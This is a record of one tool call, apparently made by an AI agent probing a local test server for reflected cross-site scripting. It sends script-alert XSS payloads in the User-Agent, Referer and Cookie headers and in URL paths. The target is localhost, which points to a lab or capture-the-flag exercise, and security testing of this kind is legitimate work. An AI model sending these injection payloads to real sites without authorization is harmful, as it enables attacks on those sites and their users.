# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察Header/Cookie/Path注入是否触发XSS反射","directly_call_identifier":"test_header_cookie_path_injection","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32868","concurrent":4,"headers":"User-Agent: \u003cscript\u003ealert('XSS')\u003c/script\u003e\nReferer: \u003cscript\u003ealert('XSS')\u003c/script\u003e\nCookie: name=\u003cscript\u003ealert('XSS')\u003c/script\u003e","https":"auto","keyword":"XSS","max-body-size":2048,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page\n/page/%3Cscript%3Ealert('XSS')%3C/script%3E\n/%3Cscript%3Ealert('XSS')%3C/script%3E\n/static/%3Cscript%3Ealert('XSS')%3C/script%3E\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10}}
```

